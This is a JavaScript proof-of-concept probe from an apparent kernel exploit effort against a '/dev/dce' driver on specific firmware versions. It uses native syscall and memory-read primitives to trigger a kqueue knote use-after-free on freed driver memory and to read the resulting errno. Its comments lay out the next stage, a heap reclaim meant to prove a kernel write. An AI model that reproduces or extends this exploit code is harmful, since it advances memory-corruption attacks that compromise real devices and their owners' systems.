// F7 ISOLATION (errno-characterized, NO reclaim): static analysis of 13.60(live)+14.22 finds NO drain of
// the softc+0x30 knlist in the dce close path (d_close is a no-op stub), so the dangling knote should
// SURVIVE close with no race — yet Stage-3 saw post-close EV_DELETE return -1 (collapsed). This probe runs
// the deterministic sequence synchronously in poc_main via native_syscall and reads the TRUE errno of the
// post-close EV_DELETE (the -1 collapse hides ENOENT vs EINVAL vs 0). NO reclaim, NO forged content:
//   - EV_DELETE errno == ENOENT(2)  => close REMOVES the knote from kq_knhash (findkn miss) — deterministic
//     fire is dead on 14.00 via some close-path step the 13.60/14.22 kernels don't show; go race or bank.
//   - EV_DELETE ret==0 / errno==0   => knote SURVIVED close and fired knlist_remove on the freed softc+0x30
//     residual (benign) content — deterministic path is ALIVE and Stage-3's -1 came from the reclaim, not
//     close; next: add a userland-arming reclaim and prove the write.
//   - other errno                   => rewrites the model; report it.
// Fires knlist_remove on the just-freed softc at most once; in the few calls between close and EV_DELETE the
// 0x98 slot almost certainly still holds the knlist_init mtx pointer (CFI-valid => benign), low panic risk.
// Does NOT reopen /dev/dce. Lint: ./lint.sh.

const SYS_OPEN = 0x5, SYS_CLOSE = 0x6, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, EV_DELETE = 0x0002, SEL = 6;

function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '2': 'ENOENT', '9': 'EBADF', '14': 'EFAULT', '22': 'EINVAL', '42': 'ENOPROTOOPT' };
  return m['' + n] || `errno=${n}`;
}

// native_call throws NATIVE_RETURN_ADDRESS / STACK_CAPTURE_* during the capture phase BEFORE the real
// syscall executes (call.js: capture precedes the trigger), so retrying those is side-effect-safe.
function capture_retryable(msg) { return /NATIVE_RETURN_ADDRESS|STACK_CAPTURE/.test(msg); }
function sc(id, args) {
  for (let i = 0; i < 12; i++) {
    try { return Number(native_syscall(id, args)); }
    catch (e) { if (!capture_retryable(String((e && e.message) || e))) throw e; }
  }
  throw new Error('CAPTURE_RETRY_EXHAUSTED');
}
function errno_now() {
  let ep;
  for (let i = 0; i < 12; i++) {
    try { ep = native_call(native_context.targets.errno_fn, []); break; }
    catch (e) { if (!capture_retryable(String((e && e.message) || e))) throw e; if (i === 11) return 'cap-exhausted'; }
  }
  const epn = typeof ep === 'bigint' ? Number(ep) : ep;
  if (!epn || epn <= 0x1000) return 'bad-ptr';
  try { return read_uint32(read_memory(epn, 4, 'F7E'), 0); } catch (e) { return `read-fail:${e && e.message}`; }
}

function poc_run() { return []; }

function poc_main() {
  try {
    const path = malloc(16); const nm = '/dev/dce';
    for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
    write8(path + nm.length, 0);

    const IDENT = (BigInt(SEL) << 48n) | 1n;
    const mk = (flags) => { const k = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(k + i, 0n); write64(k + 0x00, IDENT); write16(k + 0x08, DCE_FILTER); write16(k + 0x0a, flags); return k; };
    const kadd = mk(EV_ADD), kdel = mk(EV_DELETE);

    const fd = sc(SYS_OPEN, [path, O_RDWR, 0]);
    const kq = sc(SYS_KQUEUE, []);
    const r_add = sc(SYS_KEVENT, [kq, kadd, 1, 0, 0, 0]);
    const e_add = errno_now();
    beacon('F7E', `open=${fd} kq=${kq} EV_ADD ret=${r_add} errno=${e_add}(${typeof e_add === 'number' ? errname(e_add) : '?'})`);
    flush_beacons();

    const r_close = sc(SYS_CLOSE, [fd]);
    const e_close = errno_now();

    const r_del = sc(SYS_KEVENT, [kq, kdel, 1, 0, 0, 0]);
    const e_del = errno_now();
    beacon('F7E', `close ret=${r_close} errno=${e_close} | POST-CLOSE EV_DELETE ret=${r_del} errno=${e_del}(${typeof e_del === 'number' ? errname(e_del) : '?'})`);
    flush_beacons();

    let v;
    if (e_del === 2) v = 'ENOENT => close REMOVES the knote from kq_knhash (findkn miss). Deterministic fire dead on 14.00 via an unseen close-path step; next is the plant-race or banking F7.';
    else if (r_del === 0 || e_del === 0) v = 'EV_DELETE SUCCEEDED post-close => knote SURVIVED close and knlist_remove fired on the freed softc+0x30 (benign residual). Deterministic path is ALIVE; Stage-3 -1 came from the reclaim step, not close. Next: userland-arming reclaim + prove the write.';
    else v = `EV_DELETE errno=${e_del}(${typeof e_del === 'number' ? errname(e_del) : '?'}) — not ENOENT and not success; model needs revision. Report this value.`;
    beacon('F7E', `VERDICT ${v}`);
    flush_beacons();
  } catch (e) {
    beacon('F7E', `EXC ${String((e && e.message) || e).slice(0, 90)}`);
    flush_beacons();
  }
}
